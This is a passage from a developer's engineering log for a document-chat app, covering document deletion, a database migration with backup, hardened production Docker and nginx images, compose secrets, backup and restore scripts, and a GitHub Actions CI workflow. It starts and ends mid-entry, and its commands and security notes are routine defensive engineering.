- `frontend/src/features/chat/SourcesPanel.tsx`, `Conversation.tsx`, `saved-chat.ts`,
  `chat-context.ts`: deleted sources.
- `frontend/src/features/admin/AdminPage.tsx`, `useAdmin.ts`: the clean-up part.
- `frontend/src/components/icons.tsx`: `TrashIcon`.
- Tests: `documents.test.tsx`, `history.test.tsx`, `admin.test.tsx`.

**How it works:**
1. A click on the bin sets `asked` to that document. The dialog is shown for it.
2. The dialog is a Radix `AlertDialog`. The focus starts on "Cancel". Escape and "Cancel"
   close it. A click next to it does nothing.
3. "Delete" starts a TanStack Query mutation. While it runs, the button says "Deleting…"
   and further clicks and Escape do nothing.
4. The server says 204 (or 404, which also means "gone"). Only then the cache changes:
   the document leaves the loaded pages, `total` goes down by one, its thumbnail and video
   leave the memory, its ID is written into the list of deleted documents of this tab, and
   the list is asked for again.
5. The server says no (429, 503, no network): the dialog stays, shows the message, and
   the button becomes "Try again". The document stays in the list.
6. The Sources panel gets a set of deleted IDs: those that the server named in the
   history, plus those that were deleted in this tab. A deleted source shows the note and
   asks for no thumbnail and no video.

**Key concepts:**
- **Alert dialog:** a dialog that needs an answer (`role="alertdialog"`). Unlike a normal
  dialog, a click outside does not close it. Used for things that cannot be undone.
- **Mutation (TanStack Query):** a request that changes something. It is never repeated by
  itself, unlike a query. It has `isPending`, `error` and callbacks.
- **Pessimistic update:** change the screen only after the server has agreed. The opposite
  (optimistic) shows the result at once and takes it back on an error. For a deletion a
  short wait is better than a document that comes back.
- **Cache as shared state:** the page and the sidebar read the same cache entry, so one
  `setQueryData` changes both. No prop or context is needed.
- **Focus management:** a dialog gives the focus back to what opened it. Here that button
  is gone with its row, so the list takes the focus, and a hidden `role="status"` text
  tells screen readers what happened.
- **Idempotent request:** `DELETE` twice has the same result as once. So a 404 on a
  second try can be treated as success.

**Decisions:**
- *Wait for the server, then remove the row* instead of removing it at once. Rejected
  because a failed deletion would make the document jump back, and the user would not
  know if it is deleted.
- *A plain button for "Delete"* instead of `AlertDialog.Action`. Rejected because Action
  closes the dialog on the click, before the server has answered, so an error would have
  no place.
- *Keep the IDs of this tab's deletions in the query cache* instead of loading every open
  chat again. Rejected because an answer of this visit lives only in the page, not on the
  server's history answer, and a logout empties the cache anyway.
- *Button on the Documents page only* (approved in the plan). The sidebar is for moving
  around. A bin there is easy to hit by mistake.

**Commands:**
```bash
cd frontend
npm run lint
npm test          # 283 passed
npm run build
```

**Interview Q&A:**
1. *Why does a 404 count as success here?* The user wanted the document gone, and it is.
   It happens when another tab deleted it, or when the first answer got lost and the user
   tries again. Only the code `document_not_found` counts, not any 404.
2. *How does the sidebar know that a document was deleted on the page?* Both use the same
   query key. The mutation writes the new list into the cache, and every component that
   watches this key renders again.
3. *How do you stop a double click from deleting twice?* The handler returns while the
   mutation is pending, and the button is marked `aria-disabled`. And if two requests were
   sent, the second gets 404, which is handled.

**Gotchas:**
- **The page behind an open dialog is hidden from the accessibility tree.** Radix sets
  `aria-hidden` on it. Tests that look for the list by role need `{ hidden: true }` there.
- **`focus()` inside the close handler was lost.** The dialog was still open and holds
  the focus. The right place is `onCloseAutoFocus`, which runs after it has closed.
- **The list unmounted with its last row,** and took the dialog and the announcement with
  it. The empty state is now inside `DocumentList`, which stays mounted.
- **Data set with `setQueryData` is thrown away after 5 minutes without a watcher.** The
  list of deleted IDs gets `gcTime: Infinity` through `setQueryDefaults`.
- **Vitest could not start its workers** while the backend tests were running: too little
  free memory. Run them one after the other.

## 2026-12-20 — Phase 10.0d: Deletion in the running stack (migration, rebuild, live check)

**Built:** Nothing new in the code. The second migration was applied to the development
database after a backup. The `api`, `worker` and `frontend` containers were rebuilt one
after the other. One disposable document was uploaded and deleted in the running stack,
and its clean-up was followed to the end. `docs/data-lifecycle.md` was rewritten.

**Files:**
- `docs/data-lifecycle.md`: the two moments, the four layers against late writes, upload
  announcements, the admin view, and the open cases before a public deployment.
- `NOTES.md`: the entries for 10.0b, 10.0c and 10.0d.
- Outside the repository: `D:\AI Project\documind-backups\db-before-keep-cleaned-deletions-20261220.dump`.

**How it works:**
1. Backup: `pg_dump -Fc` inside the postgres container, written to a folder outside the
   repository. `pg_restore -l` listed all 9 tables, so the file can be read.
2. Before and after the migration, one query per table gave the number of rows and a
   checksum of all rows. Only the line with the migration version changed.
3. The live check used a PDF with one empty page. Processing stops with "no text" before
   an embedding is bought, so it cost nothing.
4. The worker was still reading the PDF when the document was deleted. So the first
   clean-up attempt could not get the lock and stepped back (`document_busy`). A minute
   later it removed the file. A minute after that it looked again and found nothing.
5. After the check, the same queries gave the same checksums for all seven tables with
   user data. The only new row is the tombstone in `document_deletions`.

**Key concepts:**
- **Backup before a migration:** a migration changes the structure of real data. The dump
  is the way back if it goes wrong. A backup that was never opened is not a backup, so it
  is at least listed.
- **Checksum of a table:** `md5` over all rows in a fixed order. Two equal checksums mean
  that no row was added, removed or changed. It is faster to compare than the rows.
- **Disposable test data:** data that exists only for the check and is removed by it.
  The check never touches a document that was there before.
- **Rolling rebuild, one service at a time:** each container is built and started, and
  the next one only follows when it is healthy. A broken image stops the line early, and
  the machine never builds two images at once.
- **Eventual consistency:** the app says "deleted" at once, and the disk follows a little
  later. The states `pending`, `confirming` and `verified` make that gap visible.

**Decisions:**
- *Apply the migration before the rebuild.* The new column has a default and the new
  status is only an extra allowed value, so the old code keeps working with the new
  table. The other order would start new code on an old table.
- *A blank PDF for the live check* instead of a real document. Rejected because a real
  one buys embeddings, and the rule for this step was "no paid calls". Vectors are
  covered by the integration tests with the real ChromaDB.
- *No automatic sweep for unknown files and vectors.* It is written down as a deployment
  blocker instead (case 3 in the document), because a wrong sweep deletes living data.

**Commands:**
```bash
docker compose exec -T postgres sh -c 'pg_dump -Fc -U "$POSTGRES_USER" -d "$POSTGRES_DB"' > ../documind-backups/NAME.dump
cd backend && uv run alembic upgrade head && cd ..
docker compose up -d --build --wait api
docker compose up -d --build --wait worker
docker compose up -d --build --wait frontend
docker compose ps
# Follow a clean-up (IDs only):
docker compose exec -T postgres sh -c 'psql -U "$POSTGRES_USER" -d "$POSTGRES_DB" -c "select document_id, status, attempts, checks, last_error, next_attempt_at from document_deletions order by created_at desc limit 5"'
docker compose logs worker --since 10m | grep document_cleanup
```
Full regression at the end: `uv run pytest` 1987 passed, 2 skipped. `uv run pytest -m
integration` 516 passed in 19 min 53 s. `npm test` 283 passed.

**Interview Q&A:**
1. *How did you check that the migration did not hurt existing data?* A backup first.
   Then a row count and a checksum for every table before and after. Only the version of
   the migration was different.
2. *The user sees "deleted". Is the file gone at that moment?* Not yet. The row is gone,
   so nothing in the app can reach the file. A worker removes it, normally within seconds.
   In my live check it took a minute longer, because another worker was still reading the
   file and the clean-up waited for it. The documentation says this openly.
3. *What would you still do before real users?* Build account deletion, make sure one
   ChromaDB and one storage belong to exactly one database, back up the three places
   together, and add an alarm for clean-ups that have failed. They are listed as open
   cases in `docs/data-lifecycle.md`.

**Gotchas:**
- **The blank PDF needed 38 seconds** to be refused, on a machine with under 1 GB of
  free memory. My script waited 30 seconds and saw "processing". That turned the check
  into a test of "delete while processing", which worked as designed.
- **The first clean-up attempt is not a failure.** `document_busy` with attempt 1 looks
  like a problem on the admin page for a minute. It is the lock doing its work.
- **Vitest and the backend tests cannot run together here.** Too little memory: the test
  workers do not start. Everything ran one after the other.
- **A phone has no sidebar on the screen.** My browser script waited for "My Documents
  (3)" and timed out at 390 px. It now waits for the row to leave the list.

## 2026-12-20 — Phase 10.1a: Production image of the backend, secrets as files

**Built:** A second Dockerfile for the backend, only for production: two stages, a fixed
user that is not root, no auto-reload, with the migrations inside. The settings can now
read secrets from files, which is how production gets them. Development is unchanged.

**Files:**
- `backend/Dockerfile.prod`, `backend/Dockerfile.prod.dockerignore` (new)
- `backend/src/app/core/config.py`: `secrets_dir()`, and `get_settings()` uses it
- `backend/src/app/api/rate_limits.py`: only the comment of `address_of`
- `backend/tests/test_config.py`: seven new tests. `backend/tests/test_proxy_headers.py` (new)

**How it works:**
- Stage 1 (`build`) has `uv`. It installs the locked packages into `/app/.venv`, then our
  own code as a normal package (`--no-editable`). Stage 2 (`run`) starts again from the
  plain Python image and copies only `/app/.venv`, `alembic.ini` and `migrations`. `uv` and
  the sources never reach the image that runs.
- The user is created with the number 10001, no home folder and no shell. Only
  `/app/uploads` belongs to it. Everything else belongs to root, so the app cannot change
  its own code.
- `SECRETS_DIR=/run/secrets` tells the settings to look for files. pydantic-settings reads
  a setting from the file with its name (`jwt_secret`) if no variable has it. The order is:
  variable, `.env` file, secret file. Without `SECRETS_DIR` nothing changes.
- Uvicorn runs without `--reload` and without the `server` header. It reads
  `FORWARDED_ALLOW_IPS` by itself: the one address that may say who the visitor is.

**Key concepts:**
- **Multi-stage build:** several `FROM` lines in one Dockerfile. Each starts a new image,
  and `COPY --from=build` takes single folders over. Tools for building stay behind.
- **Non-root container:** root in a container is root of the kernel with fewer walls
  around it. A user with a number and no rights turns a bug in the app into a small bug.
- **Fixed UID:** Linux checks the number, not the name. A fixed number keeps the files in
  a volume readable after every rebuild.
- **Secrets as files:** a variable shows up in `docker inspect`, in `/proc/1/environ` and
  in every crash report that dumps the environment. A file in `/run/secrets` does not.
- **Image pinned by digest:** `python:3.11-slim@sha256:...`. A tag can be moved to other
  bytes. A checksum cannot.
- **Trusted proxy:** behind a proxy, every connection comes from the proxy. The server
  may believe `X-Forwarded-For` only from an address it was told to trust.

**Decisions:**
- A separate `Dockerfile.prod`, not one Dockerfile with two targets. Rejected: targets,
  because the development file would have to change, and a forgotten `--target` would
  ship the reload server.
- The folder of secrets is named by a variable, not fixed to `/run/secrets`. Rejected:
  always reading `/run/secrets` if it exists. A folder that happens to exist on a
  developer's machine would then change the settings without anybody asking.
- A named folder that is missing stops the app. Rejected: ignoring it. The app would fail
  later with "jwt_secret missing", which hides the real mistake.
- ffmpeg stays the Debian package (457 MB). Rejected: a static build (about 100 MB). Its
  security repairs would then be our job, and ffmpeg opens files of strangers.
- Bytecode is compiled in the build. Rejected: at start. The file system is read-only, so
  Python would compile everything again in memory at every start.

**Commands:**
```
docker build -f backend/Dockerfile.prod -t documind-backend:prod backend
docker run --rm --read-only --network none --tmpfs /tmp documind-backend:prod id
uv --directory backend run pytest tests/test_config.py tests/test_proxy_headers.py --no-cov
```

**Interview Q&A:**
1. *Why does a multi-stage build make an image safer, not only smaller?* What is not in
   the image cannot be used by an attacker: no package installer, no compiler, no sources.
   Here the size barely changed (1.73 GB to 1.67 GB), but `uv` is gone and the code
   belongs to root.
2. *Why read secrets from files when variables are simpler?* A variable is copied into
   every child process and shown by `docker inspect`. A file is read once by the program
   that needs it, and a container sees only the files it was given.
3. *What does `--forwarded-allow-ips` do, and what happens with `*`?* It lists the
   addresses whose `X-Forwarded-For` Uvicorn believes. With `*`, every client can write
   the header and choose his own address, and the login limits count nothing.

**Gotchas:**
- **The image is almost as large as before.** ffmpeg (457 MB) and the Python packages
  (634 MB) are nearly all of it, and the development image never had a compiler. The
  honest number is in `docs/deployment.md`.
- **mypy did not accept the test of the proxy check.** Starlette and Uvicorn describe the
  same interface (ASGI) with different types. Two `cast` calls with a comment.
- **ruff marked test values as hard-coded passwords** (S105, S106). Four `noqa` with the
  reason; the values are test data.
- **A non-editable install moves the code.** `app` is now in
  `/app/.venv/lib/python3.11/site-packages/app`, so the "repository root" of the settings
  points into the virtual environment. Nothing is there, which is right: no `.env` is
  read, and `UPLOAD_DIR` is set to a full path.

## 2026-12-20 — Phase 10.1b: Production image of the frontend (nginx)

**Built:** The page is now built once and served by nginx as plain files: 30 MB instead
of 725 MB. nginx also gives the page its security headers, passes `/api` on to the API
without collecting the answer, and writes the address headers anew so nobody can forge
them. A check with a stand-in API proves all of that without the real backend.

**Files:**
- `frontend/Dockerfile.prod`, `frontend/Dockerfile.prod.dockerignore` (new)
- `frontend/nginx/default.conf.template`, `page-headers.conf`, `18-documind-settings.envsh` (new)
- `backend/tools/proxy_check.py` (new): the stand-in API and the checks
- `deploy/proxy-check/docker-compose.yml` (new)

**How it works:**
- Stage 1 runs `npm ci` and `npm run build` in a Node image. Stage 2 is
  `nginx-unprivileged` with only `dist/` and three configuration files.
- The image fills in `${NAME}` in the template when the container starts. Our small
  script runs just before: it checks `API_UPSTREAM`, `HSTS_ENABLED`, `MAX_UPLOAD_MB` and
  `TRUSTED_PROXIES`, and stops the container with a clear message if one is wrong.
- `location /api/`: `proxy_buffering off`, so each event of an answer goes to the browser
  when it arrives. `proxy_request_buffering off`, so an upload goes straight on. The body
  limit is 5 MB above the API's, so the API can refuse in its own words.
- `X-Forwarded-For` and `X-Real-IP` are set to `$remote_addr`. `Forwarded` is emptied.
- HSTS is sent only if `HSTS_ENABLED=true` **and** the visitor came by HTTPS. nginx knows
  the second only from a proxy in `TRUSTED_PROXIES`.
- `/assets/` is kept for a year (the file names hold a checksum). `index.html` is never
  used without asking. Every other address gets `index.html`.

**Key concepts:**
- **Static serving:** after `vite build`, the frontend is a few files. No Node is needed
  to serve them.
- **Reverse proxy, same origin:** page and API share one address, so the browser needs no
  CORS, and the API needs no port of its own.
- **Proxy buffering:** by default nginx collects an answer before it passes it on. For
  server-sent events that turns a stream into one late block.
- **Content-Security-Policy:** a list of what the page may load. A script that somebody
  manages to inject is not on the list, so the browser does not run it.
- **HSTS:** "only HTTPS for this host for a year". Only meaningful over HTTPS.
- **SPA fallback:** `/documents` is no file. `try_files $uri /index.html` gives the app,
  and React shows the right page.

**Decisions:**
- `nginxinc/nginx-unprivileged`, not the official image. Rejected: `nginx` with `user`
  changes, because its first process is root and it listens on port 80, which needs root.
- nginx decides about HSTS alone and removes the header of the API. Rejected: letting the
  API send it. The API cannot know whether the visitor reached nginx by HTTPS.
- `X-Forwarded-For $remote_addr`, not `$proxy_add_x_forwarded_for`. Rejected: appending,
  because the visitor's forged start of the list would stay in the header.
- The stand-in API sends no `X-Accel-Buffering: no` (the real API does). So the check
  proves the configuration of nginx, not that header.
- `style-src` allows inline styles. Rejected: forbidding them. Checked in Chrome: the
  dialog library adds a `<style>` element while a dialog is open, and it was blocked.

**Commands:**
```
docker build -f frontend/Dockerfile.prod -t documind-frontend:prod frontend
make prod-proxy-check          # 33 checks against nginx with the stand-in API
```

**Interview Q&A:**
1. *Your chat streams tokens. What must a proxy in front not do?* Collect the answer.
   `proxy_buffering off` in nginx. I tested it: five events 0.4 s apart arrive over 1.6 s;
   with buffering on, all five arrive together after 2 s and the check fails.
2. *How do you stop a client from forging his IP address behind a proxy?* The proxy
   overwrites the header with the address it saw, the app believes the header only from
   the proxy's address, and the app has no port of its own.
3. *Why must `index.html` not be cached but the scripts may be, for a year?* The scripts
   have a checksum in their name: new content means a new name. `index.html` has a fixed
   name and lists the current scripts, so an old copy would load scripts that are gone.

**Gotchas:**
- **nginx ran with its default configuration, and my build check passed.** `COPY --chmod=0644`
  also gave the new *folder* `templates` the rights 0644. A folder without "x" cannot be
  entered, so user 101 could not read the template. The start script of the image only
  warns, and `nginx -t` then tested nginx's own default file. Fixed: the rights are set
  with `chmod` per folder and file, and the build now also greps the result for a line
  that only our configuration has.
- **The script that finds the name servers runs before ours** (15 before 18). Setting its
  switch inside our script was too late. It is an `ENV` line in the Dockerfile now.
- **`up --wait` returned before nginx answered.** The check stack had no health check, so
  "started" counted as ready. Added one.
- **A check of mine was wrong.** It announced a 24 MB body and never sent it. Without
  request buffering nginx rightly waited, and the check timed out. It now sends the body.

## 2026-12-20 — Phase 10.1c: Production compose file, secrets, backup scripts

**Built:** `docker-compose.prod.yml`: seven services with their own project name,
networks and volumes. Every container is locked down the same way, secrets are files,
only nginx has a port, and the API starts only after the migrations. A script creates the
secrets, two scripts back up and restore all three stores together, and a test file reads
the compose file and fails if a rule is broken.

**Files:**
- `docker-compose.prod.yml`, `.env.prod.example` (new)
- `deploy/chroma/Dockerfile`, `deploy/backup.sh`, `deploy/restore.sh` (new)
- `backend/tools/make_secrets.py` (new)
- `backend/tests/test_production_stack.py`, `backend/tests/test_make_secrets.py` (new)
- `Makefile`: nine `prod-*` targets. The old targets are unchanged
- `.gitignore`: `.env.prod`, `secrets/`, `backups/`
- `.pre-commit-config.yaml`: the hook that blocks `.env` files lets `.env.prod.example` pass
- `backend/pyproject.toml`, `backend/uv.lock`: `pyyaml` and `types-pyyaml` for the tests

**How it works:**
- `x-hardening` holds the rules for every container: `read_only`, `cap_drop: [ALL]`,
  `no-new-privileges`, restart, log rotation. Each service adds its user, memory limit
  and process limit.
- Four networks. `data` is internal: the database, Redis and ChromaDB have no way out.
  `edge` holds only nginx and the API, with a fixed address for nginx. `egress` is the way
  out for the API and the worker. `public` carries the one published port.
- `migrate` runs `alembic upgrade head` and ends. The API and the worker wait for
  `service_completed_successfully`.
- `make_secrets.py` writes random values for the JWT secret and the two passwords, and
  builds `database_url` and `redis_url` from them, also from passwords that already
  exist. It never overwrites and never prints a value. It writes the example value into
  `openai_api_key`, which the app refuses, so the stack cannot start without a real key.
- ChromaDB's image runs as root and has no data folder. Our three-line image adds an
  empty `/data` that belongs to user 10002.

**Key concepts:**
- **Compose secrets:** a file on the machine, shown read-only inside chosen containers at
  `/run/secrets/<name>`.
- **Internal network:** a Docker network without a gateway. Containers on it talk to
  each other and to nobody else.
- **Capabilities:** root's power cut into about 40 pieces. `cap_drop: [ALL]` takes all
  of them away; none of our programs needs one.
- **Read-only root file system:** the image cannot be changed while it runs. What must be
  written is a volume or a `tmpfs` (memory).
- **One-shot service:** a container that does one job and ends, with others waiting for
  its exit code.
- **Config test:** a normal pytest file that parses YAML. It checks the file, not a
  running system, so it is fast and runs without Docker.

**Decisions:**
- A standalone file with its own project name. Rejected: an override file on top of
  `docker-compose.yml`. A forgotten `-f` would start production settings on the volumes of
  development.
- Secret files `0444` in a folder `0700`. Rejected: files `0600`. The containers are not
  root, and a `0600` file of another user cannot be read by them (checked: "Permission
  denied"). The folder keeps other users of the machine out.
- The Redis password is given on the command line, read from the file, with `exec`.
  Rejected: a pipeline that feeds a config to Redis. Then a shell would be the first
  process and Redis would not get the stop signal. Redis replaces its command line with a
  title, and `docker top` showed `redis-server *:6379`, no password.
- A small ChromaDB image, not a root container that runs `chown` first. Rejected: the
  init container, because then one container of the stack would run as root.
- The backup stops the app. Rejected: a backup while it runs. The three stores cannot be
  frozen at the same moment from outside, and a matching set is the whole point.
- Restore builds the database next to the old one and swaps by renaming. Rejected: drop,
  then restore. A broken dump would leave no database at all.
- `HSTS_ENABLED` has no default. Rejected: `false`. A public server would then quietly
  run without it.

**Commands:**
```
make prod-secrets && make prod-build && make prod-up
make prod-backup
make prod-restore from=backups/documind-<UTC time>
uv --directory backend run pytest tests/test_production_stack.py tests/test_make_secrets.py --no-cov
```

**Interview Q&A:**
1. *How do you make sure migrations run before the app, and only once?* A one-shot
   service runs them, and the app services depend on it with
   `service_completed_successfully`. Two app containers never migrate at the same time,
   and a failed migration keeps new code off old tables.
2. *Your database has a password. Why also hide it on a private network?* Layers. The
   network stops strangers, the password stops another container that was taken over,
   and no port on the host stops a mistake in the firewall.
3. *How do you back up a system with a database, a vector store and files?* Together and
   quiet: stop the writers, dump the database, copy the other two, write checksums, start
   again. Restore checks the checksums first and replaces all three.

**Gotchas:**
- **A new volume takes over the owner of the folder in the image.** That is why
  `/app/uploads` and `/data` are created and `chown`ed in the Dockerfiles. Without it the
  volume belongs to root and a non-root container cannot write.
- **The pre-commit hook blocks every `.env.*` file,** also `.env.prod.example`. Its
  exception now covers that one name. `.env.prod` itself stays blocked, which is right.
- **My test took `REFRESH_TOKEN_DAYS` for a secret** because the name contains "TOKEN".
  The two lifetime settings are named as exceptions.
- **`VAR=x command` does not work in every shell that `make` uses on Windows.** The
  Makefile exports the variables with `export` instead.
- **Git Bash turns `/data` into `C:/Program Files/Git/data`** in arguments of `docker`.
  The two scripts set `MSYS_NO_PATHCONV=1`.

## 2026-12-20 — Phase 10.1d: The production stack, started and checked

**Built:** Nothing new to ship. The stack ran as a separate test project
(`documind-prodtest`, own volumes, throwaway secrets, an OpenAI key that is not real), was
checked from the outside and the inside, and was removed again. The development stack was
stopped for that time and is back with the same data. `docs/deployment.md` holds the
results and the list of blockers.

**Files:**
- `docs/deployment.md` (new), `docs/README.md`, `docs/data-lifecycle.md` (one pointer)
- `frontend/nginx/page-headers.conf`: a comment, after the Chrome experiment

**How it works (what was done, in order):**
1. Looked for running work in development: queue empty, no document in work, no clean-up
   waiting. Saved a checksum of every table. Stopped the six containers with
   `docker stop` (nothing removed).
2. Built the three images and started the test project with
   `COMPOSE_PROJECT_NAME=documind-prodtest`. Compose puts that name in front of every
   volume, so it could not touch `documind_*`.
3. Inside: user, capabilities, read-only file system, rights of secrets and volumes,
   which names each container can resolve, which can reach the internet.
4. Outside, through nginx: health, headers, the login limit with forged addresses, a
   blank PDF uploaded, processed ("no text", so no embedding call) and deleted.
5. Chrome (Playwright): login, documents with the delete dialog, chat, reloads. It
   listened for `securitypolicyviolation`.
6. Disposable data in all three stores (a user and a document, three vectors, a file).
   `down` and `up`: identical. Backup, then everything deleted and junk added, then
   restore: identical to the backup moment, junk gone, login works.
7. Removed the test containers, its networks and its four volumes by name. Started
   development again: six containers healthy, all seven tables identical.

**Key concepts:**
- **Project name in Compose:** the prefix of every container, network and volume. Two
  projects from the same file are fully separate.
- **Smoke test:** a few requests from outside that show the whole chain works. Not a
  replacement for the test suite.
- **Testing a check:** a check that cannot fail proves nothing. The streaming check was
  run once with buffering switched on, and it failed as it should.
- **Disposable data:** data made for the test, in a place made for the test. Real
  accounts and documents were never touched.

**Decisions:**
- A separate project and port, not the real project name. Rejected: testing as
  `documind-prod`. The first real start should find empty volumes (blocker 3).
- A blank PDF as test document. Rejected: a real document, because indexing it calls the
  embedding model, which costs money and needs a real key.
- The dev stack was stopped with `docker stop` and started with `docker start`.
  Rejected: `docker compose down` and `up`, because `up` could rebuild the images.
- No integration suite at the end. Only `get_settings()` changed in the app, and the
  unit suite covers it. The integration suite takes 20 minutes and tests the same code.

**Commands:** the full list with what to expect is in `docs/deployment.md`.
```
make prod-proxy-check
make prod-up && make prod-ps
curl -s http://127.0.0.1:8080/api/v1/health
make prod-backup
```

**Interview Q&A:**
1. *How do you know a container really runs without root rights?* Ask it: `id -u`,
   `CapEff` and `NoNewPrivs` in `/proc/1/status`, and a write to `/etc`. All six said:
   not 0, `0000000000000000`, `1`, "Read-only file system".
2. *How do you test a restore?* Not by reading the script. Make a backup, destroy the
   data, add junk, restore, and compare checksums of all three stores with the moment of
   the backup. Also try a damaged backup: it must change nothing.
3. *Your image got 24 times smaller in one place and 3% in another. Why?* The frontend
   needed Node only to build. The backend needs everything it has at run time: ffmpeg and
   the Python packages. A build stage only helps where build tools exist.

**Gotchas:**
- **Port 8080 was taken on this machine.** Compose started six containers and failed on
  the seventh. `PUBLISH_PORT=8088` for the test. The setting exists for exactly this.
- **On Windows, secret files look world-readable inside the container.** A Windows drive
  has no Linux rights. The real rule was checked on a Linux file system inside the Docker
  VM, with a throwaway folder that was removed afterwards.
- **The worker of development was "unhealthy" for a moment** while the first image was
  built. The disk was busy and the health check timed out after 10 seconds. It had no
  work, and it is healthy again.
- **Not checked:** a real model answer through this stack (no paid calls), Google sign-in
  with a public address, a real HTTPS proxy in front, a Linux server.
- **Render is not this.** The API and the worker share a volume here. On Render they
  cannot share a disk, so Phase 10.3 needs a storage of the S3 kind first.

## 2026-12-20 — Phase 10.2a: CI workflow for backend and frontend

**Built:** A GitHub Actions workflow that runs on every pull request and every push to
`main`: lint, format and types of the backend; unit and integration tests with both
coverage limits; lint, tests and build of the frontend; the browser tests. A last job
fails unless every other job has succeeded. A test file reads the workflow and guards its
rules. **Not run on GitHub yet**: that needs a push (step 10.2c).

**Files:**
- `.github/workflows/ci.yml` (new)
- `backend/tools/ci_gate.py` (new): decides for the last job
- `backend/tests/test_ci_workflow.py` (new): 52 tests
- `.github/dependabot.yml` (new)

**How it works:**
- Five jobs run side by side on `ubuntu-24.04`. None waits for another, so one failure
  does not hide the rest.
- `backend-tests` installs ffmpeg, runs the unit tests, starts PostgreSQL, Redis and
  ChromaDB with `make infra`, then runs the integration tests with `--cov-append`. The
  coverage data of both runs is one file. Then the two limits are asked: 80% in total
  (`fail_under` in `pyproject.toml`) and 80% for each file in `app/services`.
- `ci-ok` has `if: always()` and `needs:` all five jobs. GitHub gives it their results as
  JSON. `ci_gate.py` fails for everything that is not `success`: `failure`, `cancelled`,
  `skipped`, and a job that is missing from the results.
- The workflow uses no secret. Compose wants `JWT_SECRET` and `OPENAI_API_KEY` to read
  `docker-compose.yml`, so two made-up values are written in the file.

**Key concepts:**
- **Workflow, job, step:** a workflow is a YAML file. Its jobs run on separate fresh
  machines. A job is a list of steps on one machine.
- **`GITHUB_TOKEN` permissions:** every run gets a token for the repository. `permissions:
  contents: read` makes it read-only, so a hijacked step cannot push or change settings.
- **`pull_request` and `pull_request_target`:** the first runs the code of the pull
  request with a read-only token and no secrets. The second runs with rights of the
  repository. On a public repository only the first is safe for code of strangers.
- **Pinning an action by SHA:** `uses: actions/checkout@<40 characters>`. A tag such as
  `v7` can be moved to other code by whoever controls that repository.
- **Required check and skipped jobs:** GitHub treats a required check that was skipped as
  passed. One gate job that always runs closes that hole.
- **Concurrency group:** runs with the same group name. `cancel-in-progress` stops the
  older one. Used for pull requests, never for `main`.

**Decisions:**
- One workflow in which every job always runs. Rejected: several workflows with path
  filters. A required check that a filter skips stays "waiting" for ever, and a change in
  one folder can break a test in another.
- Infrastructure from `docker-compose.yml`, not GitHub's `services:`. Rejected:
  `services:`, because the tests demand `cluster_name=documind-docker`, and a service
  container cannot be given a command.
- The gate is a small Python file with tests. Rejected: a line of `jq` in the workflow.
  It cannot be tested without GitHub, and this is the line that decides about a merge.
- The unit step does not ask for 80%. Rejected: asking in both steps. The unit tests
  alone are at 79.90% today, because many service files are tested with a real database.
  The limit is asked once, where the data of all tests is.
- Dependabot only for actions and Docker images. Rejected: also Python and npm packages.
  Those change by hand with their lock files, and monthly pull requests for 200 packages
  would be noise.

**Commands:**
```
uv --directory backend run pytest tests/test_ci_workflow.py --no-cov
NEEDS='{"frontend":{"result":"skipped"}}' EXPECTED_JOBS=frontend python backend/tools/ci_gate.py
gh run list --workflow ci.yml        # after the first push
```

**Interview Q&A:**
1. *Your repository is public. What stops a pull request from stealing something in CI?*
   There is nothing to steal: the workflow uses no secret, runs on `pull_request` with a
   read-only token, and never pushes or deploys. A test fails if a secret is added.
2. *Why one "CI passed" job instead of marking five jobs as required?* A skipped required
   check counts as passed, and every new job would have to be added in the settings by
   hand. The gate always runs, reads all results, and passes only on five times `success`.
3. *How do you get one coverage number from two test runs?* The second run uses
   `--cov-append`, so both write to the same data file. The report and the limit then see
   every line that either run has reached.

**Gotchas:**
- **`make test` misses its own limit today: 79.90% against 80%.** Found while preparing the
  unit step. It is not caused by CI. Either a few unit tests are added, or `make test`
  stops asking for the limit. Open, for you to decide.
- **YAML reads the word `on` as `true`.** The rules test finds the triggers under the key
  `True`. GitHub itself reads `on` as a name.
- **My first rule "no `secrets.` in the file" hit the path `secrets/openai_api_key`.** The
  rule now looks inside `${{ ... }}`, the only place where a workflow can read a secret.
- **The tests have only ever run on Windows.** Two are skipped there and run for the first
  time on Linux. The combined coverage was not measured locally (20 minutes). The first
  run on GitHub will show both.
- **Dependabot's docs do not say** which file names it reads or whether it updates
  checksums. Its first run will show whether it finds `Dockerfile.prod`.

## 2026-12-20 — Phase 10.2b: CI job for the production images

**Built:** The fifth job builds the three production images with a layer cache, runs the
33 checks of nginx with the stand-in API, then starts the whole production stack with
throwaway secrets and asks it ten questions. A new script, `deploy/smoke.sh`, does the
asking and also works on a developer's machine.

**Files:**
- `.github/workflows/ci.yml`: job `production-images`
- `deploy/smoke.sh` (new), `Makefile`: target `prod-smoke`
- `docs/deployment.md`: the new script, blockers 13 and 15

**How it works:**
- Three `docker/build-push-action` steps with `load: true` and `push: false`. The image
  goes to Docker on the runner under the name that `docker-compose.prod.yml` uses, and
  nowhere else. A test compares folders, files and names with the compose file.
- `cache-from` and `cache-to` with `type=gha`: BuildKit keeps its layers in the cache of
  GitHub Actions, one scope per image. `mode=max` also keeps the first stage.
- The nginx check is the three commands of `make prod-proxy-check`. It needs only
  Python's own library, so the Python of the runner is enough.
- Then: `.env.prod` from the example with `HSTS_ENABLED=false`, secrets from
  `make_secrets.py`, a made-up OpenAI key, `make prod-up`, `sh deploy/smoke.sh`.
- `smoke.sh` checks from outside (health through nginx, the page, its headers, no HSTS on
  HTTP, API docs off, a wrong login gets 401) and from inside (migrations ended with 0,
  no container is root or can write to its image, only nginx has a port).

**Key concepts:**
- **Layer cache in CI:** every run starts on an empty machine. Without a cache outside
  the machine, each build starts from nothing.
- **Build is not start:** an image can build and still fail to start (a missing file, a
  wrong user, a bad setting). Starting the stack once finds that.
- **Smoke test:** a few fast questions to a running system. It proves the chain is
  connected, not that every feature works.
- **`if: failure()` and `if: always()` on steps:** the first prints logs only when
  something broke. The second removes containers in any case.

**Decisions:**
- Three build steps, not `docker compose build`. Rejected: compose, because it has no
  simple way to use the cache of GitHub Actions per image. The test keeps both in step.
- A script for the smoke check, not lines in the workflow. Rejected: inline shell. A
  script can be run and tested here before it ever runs on GitHub.
- The smoke check makes no account and uploads nothing. Rejected: the full check of
  10.1d. That one waits 61 seconds for a rate limit and belongs to a release, not to
  every push.
- Nothing is pushed to a registry. Rejected: pushing the images for the deploy. Phase
  10.3 decides how Render gets its images, and a push needs a token that can write.

**Commands:**
```
make prod-up && make prod-smoke
make prod-smoke url=http://127.0.0.1:8088     # with another port
```

**Interview Q&A:**
1. *Why build the Docker images in CI if you do not push them?* To know on every pull
